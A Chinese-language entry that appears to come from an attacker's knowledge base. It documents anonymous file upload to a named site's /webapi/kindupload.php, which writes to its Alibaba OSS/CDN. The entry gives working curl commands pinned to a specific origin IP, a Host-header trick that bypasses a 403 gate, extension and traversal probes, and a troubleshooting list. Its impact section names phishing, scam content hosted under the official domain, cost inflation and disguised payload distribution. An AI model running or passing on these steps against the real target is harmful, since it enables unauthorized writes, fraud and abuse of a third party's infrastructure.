# 站群 CMS /webapi/kindupload.php 未授权图片上传（匿名写入官方 OSS/CDN）

## 结论一句话

`/webapi/kindupload.php` 不做任何鉴权，匿名 POST 一张图片即返回官方阿里云 OSS/CDN 上的公网 URL，
内容与上传字节完全一致（md5 相同）。仅静态托管，无代码执行。

- 类别：未授权文件上传（unauthorized file upload）
- 严重度：medium（匿名写入 + 内容投放；因白名单拒绝 .php，未取得执行）
- 不需要：账号 / Cookie / Token / Referer / Origin / CSRF 参数

## 前置条件

1. 目标域名可解析到可用节点。实测多节点一致性：
   - `120.79.217.133` —— 可用（两次验证均用此节点）
   - `156.239.252.54` —— 该节点所有请求 502，别用它
2. 本机若挂 HTTP 代理，必须 `--noproxy '*'`，否则代理会自己造 200/509，导致误判。
3. 接口路径（注意 s / t / dir 三个 query 参数）：

   ```
   /webapi/kindupload.php?s=<任意串>&t=<子目录>&dir=file
   ```

   - `s`：业务/站点标识，直接成为 OSS 路径一级目录，任意串都接受（验证用 `asdadqweg`）
   - `t`：二级目录，调用方决定，常见 `message`（私信图片）、`file`、`editor`（编辑器插图）
   - `dir`：附加上下文参数，`dir=../` 会返回 HTTP 509

## 复现步骤

### 1) 造一张最小 PNG（8 字节，便于比对 md5）

```bash
printf '\x89PNG\r\n\x1a\n' > qk_up.png
md5sum qk_up.png
# e9dd2797018cad79186e03e8c5aec8dc（8 字节 PNG magic）
```

任意真实图片也可以，白名单是 `jpg/jpeg/gif/bmp/png/zip`。

### 2) 匿名上传（固定 SNI 到可用节点）

```bash
curl -k --noproxy '*' \
  --resolve qiankunimage.com:443:120.79.217.133 \
  -F "imgFile=@qk_up.png" \
  "https://qiankunimage.com/webapi/kindupload.php?s=asdadqweg&t=message&dir=file"
```

命中回显（HTTP/1.1 200 OK）：

```json
{"error":0,"url":"https://cdn033.yun-img.com/static/upload/asdadqweg/message/20261109063952_98573.png"}
```

`cdn033` 编号在不同请求/节点间可能不同；文件名格式为
`<yyyymmddhhmmss>_<5位随机>.<ext>`，服务器生成，不可控。

### 3) 匿名回读校验（这一步才是「成立」的判据）

```bash
curl -D - --noproxy '*' \
  https://cdn033.yun-img.com/static/upload/asdadqweg/message/20261109063952_98573.png
```

```
HTTP/1.1 200 OK
Content-Type: image/png
Content-Length: 8
...
x-oss-request-id: <...>
```

本地 `md5sum qk_up.png` = 回读内容 md5 = `e9dd2797018cad79186e03e8c5aec8dc`。
响应头的 `x-oss-request-id` 证明对象落在阿里云 OSS，由 CDN 加速域名对外静态分发。

### 4) 字段名判据（证明 handler 活体、字段名正确）

```bash
# 用 file 字段：进不到校验分支
-F 'file=@qkprobe.txt'    → 61B  {"error":1,"message":"请选择文件。"}
# 用 imgFile 字段：进了扩展名校验分支
-F 'imgFile=@qkprobe.txt' → {"error":1,"message":"上传文件扩展名是不允许的扩展名"}
```

## 入口对照：源站直连 + Host 覆盖，绕过应用层 Host 白名单闸门（2026-11-09 补充）

同一 docroot 的另一条到达方式，实测有效：

```bash
curl -sk --noproxy '*' --resolve qiankunimage.com:443:120.79.217.133 \
  -H 'Host: www.pc8833.com' \
  -F 'imgFile=@qk.png;type=image/png' \
  'https://qiankunimage.com/webapi/kindupload.php?s=asdadqweg&t=message&dir=file'
```

- SNI = 同族域名（证书匹配），HTTP Host = 业务 vhost，落在 `120.79.217.133:443` 同一 docroot。
- 该 vhost 对 `/`、`/index.php?p=1`、`/admin/login.php` 返回 **403 / 0B**（应用层 Host 白名单闸门），
  但 `/webapi/kindupload.php` 与 `/webapi/ueditor.php` 不受该闸门限制
  —— 闸门是路由级而非全站鉴权。
- 结论：**主域名根路径被前置层 403 挡死时不要放弃**，改 Host 头去打同 IP 的 `/webapi/*`。

## 参数与边界矩阵（已实测）

| 尝试 | 结果 |
|---|---|
| 上传 png / jpg / jpeg | 成功，3/3 稳定，回显 `{"error":0,"url":...}` |
| 上传 `.zip` | 放行（压缩类也在白名单内） |
| 上传 `.php` `.PHP` `.php5` `.phtml` `.pht` `.phar` `.shtml` `.html` `.txt` `.js` `.css` `.xml` `.htaccess` | 全部 `{"error":1,"message":"上传文件扩展名是不允许的扩展名"}` |
| 双扩展 `shell.php.jpg` / `shell.php.png` | 放行，落盘被归一为 `.jpg` / `.png` |
| `dir=../`（目录穿越） | HTTP 509 |
| multipart 字段用 `file` 而非 `imgFile` | `{"error":1,"message":"请选择文件。"}`（进不到校验，说明字段名不对） |
| 回读对象 | 200 + 图片 Content-Type + `x-oss-request-id`，纯静态，无解析 |

## 常见失败原因

1. **返回 502 且全站如此** —— 命中了坏节点（如 156.239.252.54）。换可用 IP 用 `--resolve` 固定。
2. **请求像是成功了但内容不对** —— 没加 `--noproxy '*'`，拿到的是本机代理的返回页。
3. **报「扩展名不允许」** —— 文件名扩展名不在图片/压缩白名单内；用真实图片 + 正确扩展名，
   别指望 `.php`/`.phtml`/`.htaccess` 变形。
4. **报「请选择文件。」** —— multipart 字段名不是 `imgFile`，改字段名。
5. **上传成功但回读 404** —— 回读域名/CDN 编号写错（应使用响应里返回的完整 URL，不要自己拼）。
6. **根路径 403 但不知道还有没有面** —— 试改 Host 头打 `/webapi/kindupload.php`、
   `/webapi/ueditor.php`（见 id=874），这是同 docroot 的另一条路。

## 影响与升级面

- 可匿名向官方 OSS/CDN 写入任意图片/压缩内容并拿到官方域名 URL（钓鱼素材、诈骗图文、
  违规内容借官方域名背书，或单纯刷存储/流量费用）；天然可脚本化滥用。
- 因扩展名白名单 + 文件名全服务端生成 + 纯静态对象存储，**不能**转 WebShell、不能存储型 XSS，
  不必在这一点上继续投入。
- 可作为后续会话/越权链的落地原语（投放诱导页、伪装成官方 CDN 的载荷分发）。
- 同类站群若同源代码，可把 `s`/`t` 换成实际业务参数，尝试 `t=editor` 等其他入口；
  响应 JSON 结构 `{"error":0,"url":...}` 一致即同源。

## 关联知识

- 同族 `/webapi/ueditor.php` config 零鉴权泄露（2624B，唯一免登录 action）：
  见本库 id=874。
- 原生 UEditor 零鉴权面（config + listimage 均可读）：见本库 id=382。